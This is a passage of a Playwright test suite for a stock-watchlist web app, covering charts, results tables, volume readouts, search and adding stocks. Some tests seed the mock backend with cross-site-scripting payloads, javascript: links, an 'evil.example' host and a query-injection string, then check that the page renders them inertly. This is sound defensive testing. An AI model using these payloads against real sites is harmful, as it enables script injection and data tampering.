    """Adjustment B: the overview fetches briefs without their source list, so an older brief (no per-bullet tag) cannot name a source."""
    page, _ = open_page()
    page.click("#work .imp-sw button:has-text('All')")
    auto = page.locator("#work .card", has_text="Demo Auto Components")
    assert auto.locator(".ai").inner_text() == "A dividend record date has been announced."
    assert auto.locator(".ai-src").inner_text() == "AI summary · 1 Dec 2026", "an honest label, not a guessed source"
    assert page.problems == []


def test_a_hostile_date_source_or_link_in_a_tag_is_shown_as_text_or_dropped(open_page):
    hostile = '<img src=x onerror="window.__pwned=1">'

    def evil(be):
        g = be.briefs[0]["bullets"][0]["g"]
        g[0] = {"d": hostile, "w": hostile, "u": "javascript:alert(1)"}
        be.briefs[0]["bullets"][1]["g"] = [{"d": "2026-12-01", "w": "Plain http source", "u": "http://example.com/x"},
                                           {"d": "2026-13-45", "w": "Odd date", "u": "https://news.example/\"><script>window.__pwned=2</script>"},
                                           "junk", None, {"d": "2026-12-01", "w": 5, "u": 7}]
        be.briefs[0]["bullets"][2]["g"] = "not a list"
    page, _ = open_page(setup=evil)
    open_company(page, "DEMOFORGE")
    page.wait_for_timeout(200)
    assert page.evaluate("window.__pwned") is None and page.locator("#work img").count() == 0
    texts = page.locator(".brief .bc-src").all_inner_texts()
    assert hostile in " ".join(texts), "shown as the characters it is made of"
    assert "Plain http source" in " ".join(t for t in texts if "1 Dec 2026" in t) and "Odd date" in " ".join(texts)
    hrefs = page.eval_on_selector_all("a.bc-src", "els => els.map(e => e.href)")
    assert hrefs and all(h.startswith("https://") and "javascript:" not in h and "<" not in h and '"' not in h for h in hrefs), "markup in a link is encoded, never run"
    assert page.locator("#work script").count() == 0
    assert not [t for t in texts if "Plain http source" in t and page.locator("a.bc-src", has_text="Plain http source").count()], "an http link is not offered"
    assert page.locator(".brief .bc-card").nth(2).locator(".bc-foot .bc-src").count() == 1, "a malformed tag list falls back to the sources the bullet cites"
    assert page.problems == []


def open_company(page, ticker):
    row(page, ticker).locator(".row-main").click()
    page.wait_for_selector(".note-ta")
    wait_until(page, "document.querySelector('#work').innerText.includes('Loading') === false")


def chart_points(page) -> int:
    return len(page.locator("#work svg.chart polyline.line").first.get_attribute("points").split())


def chip_state(page, group="Chart range"):
    return {c.inner_text(): (c.get_attribute("aria-pressed"), c.is_disabled()) for c in page.locator(f'[aria-label="{group}"] .chip').all()}


def test_the_price_history_has_range_chips_and_the_all_time_high_and_low_with_their_dates(open_page):
    page, be = open_page()
    open_company(page, "DEMOFORGE")
    h = be.history["DEMOFORGE"]
    assert page.locator(".panel h2", has_text="Price history").count() == 1
    state = chip_state(page)
    assert list(state) == ["1M", "6M", "1Y", "5Y", "All"] and all(not off for _, off in state.values())
    assert state["1Y"][0] == "true" and sum(v[0] == "true" for v in state.values()) == 1, "one year is the default"
    w = page.inner_text("#work")
    assert f"₹ {h['ath']:,.2f}" in w and f"₹ {h['atl']:,.2f}" in w
    ath_day, atl_day = datetime.fromisoformat(h["ath_on"]), datetime.fromisoformat(h["atl_on"])
    assert "All-time high" in w and "All-time low" in w
    assert re.search(rf"{ath_day.day} {ath_day.strftime('%b')}\w* {ath_day.year}", w) and re.search(rf"{atl_day.day} {atl_day.strftime('%b')}\w* {atl_day.year}", w)
    assert "daily for the last year or so, weekly before that" in w
    counts = {}
    for r in ("1M", "6M", "1Y", "5Y", "All"):
        page.click(f'[aria-label="Chart range"] .chip[data-r="{r}"]')
        assert chip_state(page)[r][0] == "true"
        counts[r] = chart_points(page)
    assert counts["1M"] < counts["6M"] < counts["1Y"] < counts["5Y"] < counts["All"], counts
    assert counts["All"] == h["points"]
    assert "Since" in page.inner_text("#work .stats"), "the all-range change says where it starts"
    page.click('[aria-label="Chart range"] .chip[data-r="6M"]')
    assert "Over 6M" in page.inner_text("#work .stats")
    open_company(page, "DEMOPHARMA")
    open_company(page, "DEMOFORGE")
    assert chip_state(page)["6M"][0] == "true", "the chosen range is kept while moving between companies"
    assert page.problems == []


def test_a_recently_listed_stock_cannot_pick_a_range_longer_than_it_has_traded(open_page):
    page, be = open_page()
    open_company(page, "DEMOPHARMA")
    state = chip_state(page)
    assert state["1M"] == ("false", False)
    assert [state[k][1] for k in ("6M", "1Y", "5Y")] == [True, True, True], "ranges longer than the history are disabled"
    assert state["All"] == ("true", False), "it opens on All because a year is not available"
    assert page.locator('[aria-label="Chart range"] .chip[data-r="1Y"]').get_attribute("title") == "This stock has not traded for that long"
    assert chart_points(page) == be.history["DEMOPHARMA"]["points"]
    assert page.problems == []


def test_a_stock_without_stored_history_keeps_the_thirty_session_chart_and_says_more_is_coming(open_page):
    page, _ = open_page()
    open_company(page, "DEMOCHEM")
    assert page.locator(".panel h2", has_text="Price, last 30 sessions").count() == 1 and page.locator('[aria-label="Chart range"]').count() == 0
    assert "appears here once it has been loaded" in page.inner_text("#work")
    assert page.locator("#work svg.chart polyline.line").count() == 1
    assert page.problems == []


def test_results_show_quarterly_and_annual_tables_in_a_readable_order_in_crores(open_page):
    page, be = open_page()
    open_company(page, "DEMOFORGE")
    assert page.locator(".panel h2", has_text="Results").count() == 1
    assert "₹ crore" in page.inner_text("#work") and "lakh" not in page.inner_text("#work").lower()
    state = chip_state(page, "Results period")
    assert state == {"Quarterly": ("true", False), "Annual": ("false", False), "Balance Sheet": ("false", False)}
    labels = page.eval_on_selector_all("#work table.fintab tbody th", "els => els.map(e => e.textContent)")
    assert labels[:4] == ["Sales", "Expenses", "Operating Profit", "OPM %"], "ordered like a results page, not alphabetically"
    assert labels.index("Net Profit") < labels.index("EPS in Rs")
    heads = page.eval_on_selector_all("#work table.fintab thead th", "els => els.map(e => e.textContent)")
    assert heads[1] == "Dec 2024" and heads[-1] == "Sep 2026"
    sales = page.eval_on_selector_all("#work table.fintab tbody tr:first-child td", "els => els.map(e => e.textContent)")
    assert sales[0] == "310" and sales[2] == "341" and sales[-1] == "402", "three figures or more show whole crores"
    op = page.eval_on_selector_all("#work table.fintab tbody tr:nth-child(3) td", "els => els.map(e => e.textContent)")
    assert op[0] == "48.00" and op[2] == "55.50" and op[-1] == "71.00", "a row that never reaches 100 keeps its paise, every cell alike"
    assert page.eval_on_selector_all("#work table.fintab tbody tr:nth-child(5) td", "els => els.map(e => e.textContent)")[2] == "2.40"
    other = page.eval_on_selector_all("#work table.fintab tbody tr:nth-child(5) td", "els => els.map(e => e.textContent)")
    assert other[1] == "—", "a missing figure is a dash, not a zero"
    eps = page.eval_on_selector_all("#work table.fintab tbody tr:last-child td", "els => els.map(e => e.textContent)")
    assert eps[-1] == "−0.50" and "neg" in page.locator("#work table.fintab tbody tr:last-child td").last.get_attribute("class")
    assert page.eval_on_selector("#work table.fintab tbody tr:nth-child(4) td", "e => e.textContent").endswith("%")
    assert page.eval_on_selector("#work .res-wrap", "e => e.scrollLeft > 0"), "it opens scrolled to the latest period"
    page.click('[aria-label="Results period"] .chip[data-r="Annual"]')
    assert chip_state(page, "Results period")["Annual"][0] == "true"
    assert page.eval_on_selector_all("#work table.fintab thead th", "els => els.map(e => e.textContent)")[-1] == "TTM"
    assert page.eval_on_selector("#work table.fintab tbody tr:last-child th", "e => e.textContent") == "Dividend Payout %"
    assert page.evaluate("document.documentElement.scrollWidth <= window.innerWidth")
    assert page.problems == []


def test_a_bank_that_reports_other_headings_and_only_quarters_shows_those_as_they_are(open_page):
    page, _ = open_page()
    open_company(page, "DEMOBANK")
    assert list(chip_state(page, "Results period")) == ["Quarterly", "Balance Sheet"], "quarters, and the balance sheet tab beside them"
    labels = page.eval_on_selector_all("#work table.fintab tbody th", "els => els.map(e => e.textContent)")
    assert labels == ["Revenue", "Financing Profit", "Financing Margin %", "Net Profit", "Net margin %"]
    assert page.problems == []


def test_older_items_show_thirty_at_a_time_then_load_forty_filings_at_a_time_and_the_button_goes_when_there_are_no_more(open_page):
    page, be = open_page()
    total = len([a for a in be.anns if a["ticker"] == "DEMOLOGI"])
    assert total > 40
    open_company(page, "DEMOLOGI")
    show_all(page)                      # these filings are routine: they are under All
    assert page.locator(".cat-feed li").count() == 30 and page.locator("button.older").inner_text() == "Show more"
    page.click("button.older")          # more of what is already loaded: no request
    assert page.locator(".cat-feed li").count() == 40 and page.locator("button.older").inner_text() == "Show older filings and headlines"
    assert len([r for r in reqs(be, "GET", "/announcements") if r["query"].get("ticker") == "eq.DEMOLOGI"]) == 1
    page.click("button.older")
    wait_until(page, f"document.querySelectorAll('.cat-feed li').length === {total}")
    assert page.locator("button.older").count() == 0, "the last page was shorter than a full page"
    asked = [r["query"] for r in reqs(be, "GET", "/announcements") if r["query"].get("ticker") == "eq.DEMOLOGI"]
    assert [q["offset"] for q in asked] == ["0", "40"] and all(q["limit"] == "40" for q in asked)
    assert len(set(page.eval_on_selector_all(".cat-feed li .ttl", "els => els.map(e => e.textContent)"))) == total, "no filing is shown twice"
    assert page.problems == []


def test_a_failure_loading_older_items_is_said_and_can_be_retried(open_page):
    page, be = open_page()
    open_company(page, "DEMOLOGI")
    show_all(page)
    page.click("button.older")
    be.fail["announcements"] = 500
    page.click("button.older")
    wait_until(page, "document.querySelector('#work').innerText.includes('Could not load older items')")
    assert page.locator(".cat-feed li").count() == 40 and page.locator("button.older").is_enabled()
    be.fail.pop("announcements")
    page.click("button.older")
    wait_until(page, "document.querySelectorAll('.cat-feed li').length > 40")
    assert "Could not load older items" not in page.inner_text("#work")


def test_a_project_without_the_history_tables_still_opens_every_company(open_page):
    def drop(be):
        be.fail["stock_history"] = 404
        be.fail["stock_financials"] = 404
    page, be = open_page(setup=drop)
    open_company(page, "DEMOFORGE")
    w = page.inner_text("#work")
    assert "Demo Forge Industries Ltd" in w and "Price, last 30 sessions" in w and "Demo: Outcome of board meeting" in w
    assert page.locator(".panel h2", has_text="Results").count() == 0 and page.locator('[aria-label="Chart range"]').count() == 0
    assert toast(page) == "", "nothing is announced as an error"
    assert page.problems == []


def test_history_and_results_text_from_the_database_is_shown_as_text_and_never_run(open_page):
    hostile = '<img src=x onerror="window.__pwned=1">'

    def poison(be):
        be.financials["DEMOFORGE"]["quarterly"]["p"][0] = hostile
        be.financials["DEMOFORGE"]["quarterly"]["r"][hostile] = [1] * 8
        be.history["DEMOFORGE"]["ath_on"] = hostile
        be.history["DEMOFORGE"]["closes"]["c"][3] = hostile
    page, _ = open_page(setup=poison)
    open_company(page, "DEMOFORGE")
    assert page.locator("#work img, #work table.fintab img").count() == 0
    assert hostile in page.inner_text("#work table.fintab"), "shown as the characters it is made of"
    assert page.evaluate("window.__pwned") is None
    assert page.problems == []


# ----- trading activity: volume bars, readout and the end-of-day panel ------------------------------------------------------------------

def indian(n) -> str:
    """Whole numbers the way the page writes them: 24,68,135."""
    s = str(int(round(n)))
    head, tail = s[:-3], s[-3:]
    parts = []
    while len(head) > 2:
        parts.insert(0, head[-2:])
        head = head[:-2]
    if head:
        parts.insert(0, head)
    return ",".join(parts + [tail]) if parts else tail


def vol_bars(page) -> int:
    return page.locator("#work svg.volbars rect.bar").count()


def readout(page) -> str:
    return " ".join(page.inner_text("#work .vread").split())


def panel_text(page, title) -> str:
    return " ".join(page.locator(".panel", has=page.locator("h2", has_text=title)).first.inner_text().split())


def test_volume_bars_sit_under_the_price_line_one_per_session_on_the_same_columns(open_page):
    page, be = open_page()
    open_company(page, "DEMOFORGE")
    assert page.locator("#work svg.volbars").count() == 1
    cap = page.inner_text("#work .vcap")
    assert "Volume, shares traded each session" in cap and "End of day · NSE daily file" in cap, "the bars say what they are and how fresh"
    # a year is the default range: today's price has no exchange file yet, and 260 held sessions start a day after the year's first price
    assert chart_points(page) - vol_bars(page) == 2
    days, have = be.history["DEMOFORGE"]["closes"]["d"], set(be.activity["DEMOFORGE"]["sessions"]["d"])
    assert vol_bars(page) == len([d for d in days if d >= 20251201 and d in have])
    box = lambda sel: page.eval_on_selector(sel, "e => e.getAttribute('viewBox')").split()  # noqa: E731
    assert box("#work svg.volbars")[2] == box("#work svg.chart")[2], "one width, so a bar sits under its own day"
    xs = [float(p.split(",")[0]) for p in page.locator("#work svg.chart polyline.line").first.get_attribute("points").split()]
    centres = page.eval_on_selector_all("#work svg.volbars rect.bar", "els => els.map(e => +e.getAttribute('x') + +e.getAttribute('width') / 2)")
    assert all(min(abs(c - x) for x in xs) < 0.3 for c in centres), "every bar is on a price point"
    heights = page.eval_on_selector_all("#work svg.volbars rect.bar", "els => els.map(e => +e.getAttribute('height'))")
    assert max(heights) > 5 * min(h for h in heights if h > 0), "heights follow the volumes"
    page.click('[aria-label="Chart range"] .chip[data-r="1M"]')
    assert vol_bars(page) == chart_points(page) - 1, "the bars follow the range"
    assert page.problems == []


def test_over_longer_ranges_where_the_line_is_weekly_the_bars_take_the_width_and_carry_their_own_dates(open_page):
    page, be = open_page()
    open_company(page, "DEMOFORGE")
    page.click('[aria-label="Chart range"] .chip[data-r="All"]')
    n = be.activity["DEMOFORGE"]["points"]
    assert vol_bars(page) == n == 260, "all the daily volumes held, not one per weekly price point"
    ticks = " ".join(page.locator("#work svg.volbars text").all_text_contents())
    assert "2 Dec 2025" in ticks and "30 Nov 2026" in ticks, "its own first and last day"
    assert page.problems == []


def test_hovering_or_using_the_arrow_keys_reads_out_each_sessions_figures_with_dashes_for_what_the_exchange_left_out(open_page):
    page, be = open_page()
    open_company(page, "DEMOFORGE")
    s = be.activity["DEMOFORGE"]["sessions"]
    at_rest = readout(page)
    assert "30 Nov 2026" in at_rest and f"Volume {indian(2468135)} shares" in at_rest and "Turnover ₹ 312.46 Cr" in at_rest
    assert "Trades 41,287" in at_rest and "Delivery 42.5%" in at_rest, "the newest session is read out until something else is chosen"
    assert page.locator("#work rect.bar.on").count() == 0
    # the mouse: the sixth session from the end is one where the file had no trade count or delivery
    n = vol_bars(page)
    page.locator("#work svg.volbars").scroll_into_view_if_needed()    # the chart sits under the snapshot now, so bring it into the window before pointing at it
    b = page.locator("#work svg.volbars rect.bar").nth(n - 6).bounding_box()
    sb = page.locator("#work svg.volbars").bounding_box()
    page.mouse.move(b["x"] + b["width"] / 2, sb["y"] + sb["height"] / 2)
    got = readout(page)
    assert "23 Nov 2026" in got and f"Volume {indian(s['v'][-6])} shares" in got and f"Turnover ₹ {s['t'][-6]:,.2f} Cr" in got
    assert "Trades — Delivery —" in got, "missing is a dash, never a zero"
    assert page.locator("#work rect.bar.on").count() == 1
    page.mouse.move(5, 5)
    assert readout(page) == at_rest and page.locator("#work rect.bar.on").count() == 0
    # the keyboard: eight steps back is a session with no turnover
    page.focus("#work svg.volbars")
    for _ in range(8):
        page.keyboard.press("ArrowLeft")
    got = readout(page)
    assert "18 Nov 2026" in got and "Turnover —" in got and f"Trades {indian(s['n'][-9])}" in got
    page.keyboard.press("Home")
    assert dayfmt(s["d"][-260]) in readout(page)
    page.keyboard.press("End")
    assert "30 Nov 2026" in readout(page)
    page.keyboard.press("Escape")
    assert page.locator("#work rect.bar.on").count() == 0
    assert page.problems == []


def dayfmt(n: int) -> str:
    d = datetime(n // 10000, n // 100 % 100, n % 100)
    return f"{d.day} {d.strftime('%b')} {d.year}"


def test_the_trading_activity_panel_labels_delayed_and_end_of_day_figures_and_shows_no_order_book(open_page):
    page, be = open_page()
    open_company(page, "DEMOFORGE")
    t = panel_text(page, "Trading activity")
    assert t.startswith("Trading activity Information only")
    assert "Session volume · ~15 min delayed" in t and f"{indian(1834220)} shares" in t, "the quote's own volume says it is delayed"
    assert "End of day · 30 Nov 2026 · NSE daily file" in t, "the exchange-file figures say they are end of day, and when"
    for k, v in (("Volume", f"{indian(2468135)} shares"), ("Turnover", "₹ 312.46 Cr"), ("Trades", "41,287"), ("Average price (VWAP)", "₹ 1,265.89"),
                 ("Delivered", f"{indian(1049237)} shares"), ("Delivery", "42.5%")):
        assert f"{k} {v}" in t, (k, v)
    s = be.activity["DEMOFORGE"]["sessions"]["v"][-20:]
    assert f"Average volume over the last 20 sessions: {indian(sum(s) / 20)} shares." in t
    assert "Bid and offer depth is not shown" in t
    for word in ("buy", "sell", "target", "recommend"):
        assert word not in t.lower().replace("shares", ""), word
    assert "Volume" not in " ".join(page.locator(".xs-grid").inner_text().split()), "the old unlabelled volume cell is gone (the grid's own cell says 20-day avg volume)"
    assert "lakh" not in page.inner_text("#work").lower()
    # a stock whose quote is the end-of-day file says so
    open_company(page, "DEMOPACK")
    assert "Session volume · End of day" in panel_text(page, "Trading activity")
    assert page.problems == []


def test_a_company_without_loaded_activity_says_when_it_will_appear_and_a_bse_only_company_says_why_not(open_page):
    page, _ = open_page()
    open_company(page, "DEMOBANK")
    t = panel_text(page, "Trading activity")
    assert "appear here once the NSE daily file has been loaded" in t and "Session volume · ~15 min delayed" in t
    assert vol_bars(page) == 0 and "Turnover" not in t
    open_company(page, "DEMOFAB")
    t = panel_text(page, "Trading activity")
    assert "not shown for BSE-only listings" in t and "Session volume —" in t
    assert page.problems == []


def test_a_project_without_the_activity_table_still_opens_every_company_with_the_quotes_own_volume(open_page):
    page, be = open_page(setup=lambda be: be.fail.__setitem__("stock_activity", 404))
    open_company(page, "DEMOFORGE")
    t = panel_text(page, "Trading activity")
    assert "Session volume · ~15 min delayed" in t and "appear here once the NSE daily file has been loaded" in t
    assert vol_bars(page) == 0 and page.locator('[aria-label="Chart range"]').count() == 1, "the price history is unaffected"
    assert "Results" in page.inner_text("#work") and toast(page) == ""
    assert page.problems == []


def test_without_stored_price_history_the_thirty_session_chart_gets_the_last_thirty_volume_bars(open_page):
    page, _ = open_page()
    open_company(page, "DEMOCHEM")
    assert page.locator(".panel h2", has_text="Price, last 30 sessions").count() == 1
    assert vol_bars(page) == 30, "45 sessions are held; the last thirty are drawn"
    assert "30 Nov 2026" in readout(page) and f"{indian(2468135)} shares" in readout(page)
    page2, _ = open_page(setup=lambda be: be.fail.__setitem__("stock_history", 404))
    open_company(page2, "DEMOFORGE")
    assert vol_bars(page2) == 30 and page2.locator(".panel h2", has_text="Price, last 30 sessions").count() == 1
    assert page.problems == [] and page2.problems == []


def test_odd_values_in_the_activity_row_become_dashes_or_drop_the_session_and_are_never_run(open_page):
    hostile = '<img src=x onerror="window.__pwned=1">'

    def poison(be):
        s = be.activity["DEMOFORGE"]["sessions"]
        s["t"][-2] = -5                  # a negative turnover is not a turnover
        s["v"][-3] = hostile             # volume that is text and not a figure: that session has no bar
        s["p"][-4] = 150                 # a delivery above 100 % is not a percentage
        s["n"][-5] = "-"                 # the file's own dash
        s["w"][-5] = 0                   # a zero price is not a price
        s["d"][-7] = "2026-11-20"        # a day that is not a day number: the session is dropped
        s["q"] = s["q"][:-1]             # a column of the wrong length is unknown for every session
        s["t"][-8] = [1]                 # an array is not a figure either
    page, be = open_page(setup=poison)
    open_company(page, "DEMOFORGE")
    assert vol_bars(page) == chart_points(page) - 2 - 2, "the hostile-volume session and the badly dated one have no bar"
    assert page.locator("#work img").count() == 0 and page.evaluate("window.__pwned") is None
    t = panel_text(page, "Trading activity")
    assert "Delivered —" in t and "Turnover ₹ 312.46 Cr" in t, "an unusable column is a dash; the rest still shows"
    page.focus("#work svg.volbars")
    page.keyboard.press("ArrowLeft")
    assert "27 Nov 2026" in readout(page) and "Turnover —" in readout(page), "negative turnover: a dash, not minus five"
    page.keyboard.press("ArrowLeft")
    assert "Delivery —" in readout(page), "a delivery over 100 % is a dash"
    page.keyboard.press("ArrowLeft")
    assert "Trades —" in readout(page), "the file's dash is a dash"
    assert page.problems == []


def test_the_company_view_reads_the_activity_row_once_by_ticker_with_named_columns_and_never_writes_it(open_page):
    page, be = open_page()
    open_company(page, "DEMOFORGE")
    got = [r for r in be.log if r["path"].endswith("/stock_activity")]
    assert len(got) == 1 and got[0]["method"] == "GET" and got[0]["query"]["ticker"] == "eq.DEMOFORGE"
    assert got[0]["query"]["select"] == "sessions,points,first_on,last_on,through_on,checked_at" and "*" not in got[0]["query"]["select"]
    assert got[0]["auth"].startswith("Bearer ") and got[0]["apikey"] == wb.PUBLISHABLE
    open_company(page, "DEMOPHARMA")
    assert len([r for r in be.log if r["path"].endswith("/stock_activity")]) == 2
    assert not [r for r in be.log if r["path"].endswith("/stock_activity") and r["method"] != "GET"]
    assert be.foreign == []


def test_on_a_phone_the_volume_bars_fit_the_screen_and_the_readout_stays_visible(open_page):
    page, _ = open_page(viewport=(390, 844))
    page.locator("#rail-list li.row", has_text="DEMOFORGE").locator(".row-main").click()
    page.wait_for_selector(".note-ta")
    wait_until(page, "document.querySelector('#work').innerText.includes('Loading') === false")
    assert page.evaluate("document.documentElement.scrollWidth <= window.innerWidth")
    sb = page.locator("#work svg.volbars").bounding_box()
    assert sb["x"] >= 0 and sb["x"] + sb["width"] <= 390 and sb["height"] > 40
    assert vol_bars(page) > 100 and "30 Nov 2026" in readout(page)
    assert page.locator("#work .vread").is_visible()
    assert page.problems == []


def test_every_outside_link_opens_safely_and_only_to_the_places_it_should(open_page):
    def evil(be):
        be.stocks["DEMOFORGE"]["screener_url"] = "https://evil.example/company/DEMOFORGE/"
        be.anns += [{"id": 7, "ticker": "DEMOFORGE", "source": "bse", "title": "Demo: script link", "category": "", "detail": "", "pdf_url": "javascript:alert(1)", "published_at": wb._iso(10)},
                    {"id": 8, "ticker": "DEMOFORGE", "source": "bse", "title": "Demo: other host", "category": "", "detail": "", "pdf_url": "https://evil.example/a.pdf", "published_at": wb._iso(11)},
                    {"id": 9, "ticker": "DEMOFORGE", "source": "nse", "title": "Demo: plain http", "category": "", "detail": "", "pdf_url": "http://www.bseindia.com/a.pdf", "published_at": wb._iso(12)}]
        be.news.append({"id": 9, "ticker": "DEMOFORGE", "outlet": "Demo", "title": "Demo: script news", "snippet": "", "url": "javascript:alert(1)", "published_at": wb._iso(13)})
        be.briefs[0]["sources_json"][1]["u"] = "javascript:alert(2)"
    page, _ = open_page(setup=evil)
    row(page, "DEMOFORGE").locator(".row-main").click()
    page.wait_for_selector(".note-ta")
    page.wait_for_timeout(300)
    show_all(page)      # the odd rows are routine, so they are listed under All
    anchors = page.eval_on_selector_all("#work a[href]", "els => els.map(e => [e.href, e.rel, e.target, e.textContent])")
    assert anchors, "some links exist"
    for href, rel, target, _text in anchors:
        assert href.startswith("https://") and "evil.example" not in href and "javascript:" not in href and "http://" not in href, href
        if not href.endswith("#"):
            assert "noopener" in rel and "noreferrer" in rel and target == "_blank", href
    assert "Screener" not in page.inner_text(".co-sub")
    assert "Demo: script news" in page.inner_text("#work") and page.locator("a", has_text="Demo: script news").count() == 0
    assert page.locator("a", has_text="Open PDF").count() == 2, "only the two real exchange files get a link"
    assert page.problems == []


def test_a_company_in_the_shared_list_only_offers_to_be_added_before_a_note_can_be_kept(open_page):
    page, be = open_page()
    page.click(".switch button:has-text('Desk Core')")
    assert page.locator("#rail-list li.row").count() == 4
    row(page, "DEMOMETAL").locator(".row-main").click()
    assert "Add it to My Watchlist" in page.inner_text(".note-ta, #work .panel:last-child") or "Add to My Watchlist" in page.inner_text("#work")
    assert page.locator("textarea.note-ta").count() == 0
    page.click("text=Add to My Watchlist")
    page.wait_for_selector("textarea.note-ta")
    post = reqs(be, "POST", "/watchlist_items")[0]
    assert post["body"] == {"ticker": "DEMOMETAL", "list_scope": "personal", "group_name": "Core"}


# ----- sort, collapse, search and add ------------------------------------------------------------------------------------

def test_sorting_changes_the_order_inside_each_group_and_is_remembered(open_page):
    page, _ = open_page()
    assert rail_order(page)[:4] == ["DEMOFORGE", "DEMOCHEM", "DEMOBANK", "DEMOPHARMA"], "% change, highest first, is the default"
    page.select_option(".tools select", "az")
    assert rail_order(page)[:4] == ["DEMOBANK", "DEMOCHEM", "DEMOFORGE", "DEMOPHARMA"]
    page.select_option(".tools select", "ltp")
    assert rail_order(page)[:4] == ["DEMOCHEM", "DEMOFORGE", "DEMOPHARMA", "DEMOBANK"]
    page.select_option(".tools select", "upd")
    assert rail_order(page)[0] == "DEMOFORGE", "stocks with fresh filings or news come first"
    page.reload()
    page.wait_for_selector("#rail-list .row-main")
    assert page.input_value(".tools select") == "upd"


def test_groups_collapse_and_stay_collapsed_after_a_reload(open_page):
    page, _ = open_page()
    page.click("#rail-list .gh .tog >> nth=0")
    assert page.locator("#rail-list li.row", has_text="DEMOFORGE").count() == 0
    assert page.get_attribute("#rail-list .gh .tog >> nth=0", "aria-expanded") == "false"
    page.reload()
    page.wait_for_selector("#rail-list .gh .tog")
    assert page.locator("#rail-list li.row", has_text="DEMOFORGE").count() == 0 and page.locator("#rail-list li.row", has_text="DEMOTEXT").count() == 1


def test_search_ranks_exact_and_prefix_matches_first_and_adds_to_the_chosen_group(open_page):
    page, be = open_page()
    page.select_option("#grp", "Turnarounds")
    page.fill("#find", "demote")
    page.wait_for_selector('#find-res button[data-t]')
    found = page.eval_on_selector_all("#find-res button[data-t]", "els => els.map(e => e.dataset.t)")
    assert found[0] == "DEMOTECH" and "DEMOTEXT" in found
    assert "Added" in page.locator('#find-res button[data-t="DEMOTEXT"]').inner_text()
    page.click('#find-res button[data-t="DEMOTECH"]')
    page.wait_for_selector("#rail-list li.row:has-text('DEMOTECH')")
    post = reqs(be, "POST", "/watchlist_items")[0]
    assert post["body"] == {"ticker": "DEMOTECH", "list_scope": "personal", "group_name": "Turnarounds"}
    assert "11 of 60 stocks" in page.inner_text(".rail-foot") and page.locator("#work .card").count() == 11
    assert page.input_value("#find") == "" and page.is_hidden("#find-res")


def test_a_new_group_can_be_named_while_adding(open_page):
    page, be = open_page()
    page.select_option("#grp", "\u0000new")
    page.click("#find")
    page.fill("#find", "DEMORETAIL")
    page.wait_for_selector('#find-res button[data-t="DEMORETAIL"]')
    page.click('#find-res button[data-t="DEMORETAIL"]')
    assert "Name the new group" in toast(page) and not reqs(be, "POST", "/watchlist_items")
    page.fill(".newgrp input", "  Watch   next ")
    page.click('#find-res button[data-t="DEMORETAIL"]')
    page.wait_for_selector("#rail-list .gh:has-text('Watch next')")
    assert reqs(be, "POST", "/watchlist_items")[0]["body"]["group_name"] == "Watch next", "spaces are tidied"


def test_a_stock_already_on_the_list_is_not_added_twice(open_page):
    page, be = open_page()
    page.fill("#find", "DEMOFORGE")
    page.wait_for_selector('#find-res button[data-t="DEMOFORGE"]')
    page.click('#find-res button[data-t="DEMOFORGE"]')
    assert "already on this list" in toast(page) and not reqs(be, "POST", "/watchlist_items")


def test_the_keyboard_can_search_and_add_without_the_mouse(open_page):
    page, be = open_page()
    page.click("#find")
    page.keyboard.type("DEMOTEC")
    page.wait_for_selector('#find-res button[data-t="DEMOTECH"]')
    page.keyboard.press("Enter")
    page.wait_for_selector("#rail-list li.row:has-text('DEMOTECH')")
    assert reqs(be, "POST", "/watchlist_items")[0]["body"]["ticker"] == "DEMOTECH"
    page.fill("#find", "DEMO")
    page.wait_for_selector("#find-res button[data-t]")
    page.keyboard.press("Escape")
    assert page.is_hidden("#find-res")


def test_search_text_is_cleaned_so_it_cannot_add_conditions_to_the_query(open_page):
    page, be = open_page()
    page.fill("#find", "a),ticker.eq.x;drop table")
    page.wait_for_selector("#find-res")
    q = [r for r in reqs(be, "GET", "/stocks") if "or" in r["query"]][-1]["query"]["or"]
    # Three fixed clauses (ticker, name, BSE symbol) and nothing the typed text added:
    # the comma, bracket and semicolon in it are stripped, so it stays inside one value.
    clauses = q[1:-1].split(",")
    assert q.startswith("(") and q.endswith(")") and q.count("(") == 1 and q.count(")") == 1
    assert len(clauses) == 3 and ";" not in q
    assert [c.split(".ilike.")[0] for c in clauses] == ["ticker", "name", "bse_symbol"]
    assert all(c.count(".ilike.") == 1 for c in clauses)
    assert "No match" in page.inner_text("#find-res")


def test_a_bse_only_company_is_added_by_its_six_digit_code_and_the_name_is_optional(open_page):
    page, be = open_page()
    page.fill("#find", "543999")
    page.wait_for_selector("#find-res .bse")
    page.fill("#find-res .bse input", "D")
    page.click("text=Add BSE company")
    assert "at least 2 characters" in toast(page) and not reqs(be, "POST", "/rpc/add_bse_stock")
    page.fill("#find-res .bse input", "Demo Heritage Mills Ltd")
    page.click("text=Add BSE company")
    page.wait_for_selector("#rail-list li.row:has-text('543999')")
    assert reqs(be, "POST", "/rpc/add_bse_stock")[0]["body"] == {"p_code": "543999", "p_name": "Demo Heritage Mills Ltd"}
    assert reqs(be, "POST", "/watchlist_items")[0]["body"]["ticker"] == "543999"
    assert "BSE" in row(page, "543999").inner_text()


def test_a_bse_code_can_be_added_without_a_name_and_only_the_code_is_sent(open_page):
    page, be = open_page()
    page.fill("#find", "540123")
    page.wait_for_selector("#find-res .bse")
    assert "BSE code 540123 is not tracked yet" in page.inner_text("#find-res .bse")
    page.click("text=Add BSE company")
    page.wait_for_selector("#rail-list li.row:has-text('540123')")
    assert reqs(be, "POST", "/rpc/add_bse_stock")[0]["body"] == {"p_code": "540123"}


def test_a_six_digit_code_that_does_not_start_with_5_is_explained_and_nothing_is_added(open_page):
    page, be = open_page()
    page.fill("#find", "743999")
    page.wait_for_selector("#find-res .empty")
    assert "starts with 5" in page.inner_text("#find-res") and page.locator("#find-res .bse").count() == 0
    assert not reqs(be, "POST", "/rpc/add_bse_stock") and not reqs(be, "POST", "/rpc/add_equity_stock")


def test_a_new_nse_symbol_is_added_on_the_spot_through_the_equity_procedure(open_page):
    page, be = open_page()
    page.fill("#find", "NEWCOIND")
    page.wait_for_selector("#find-res .bse")
    assert "NSE symbol NEWCOIND is not tracked yet" in page.inner_text("#find-res .bse")
    page.click("text=Add NSE company")
    page.wait_for_selector("#rail-list li.row:has-text('NEWCOIND')")
    assert reqs(be, "POST", "/rpc/add_equity_stock")[0]["body"] == {"p_symbol": "NEWCOIND"}
    assert not reqs(be, "POST", "/rpc/add_bse_stock") and reqs(be, "POST", "/watchlist_items")[0]["body"]["ticker"] == "NEWCOIND"


def test_an_index_or_commodity_code_never_offers_the_on_demand_add(open_page):
    page, _ = open_page()
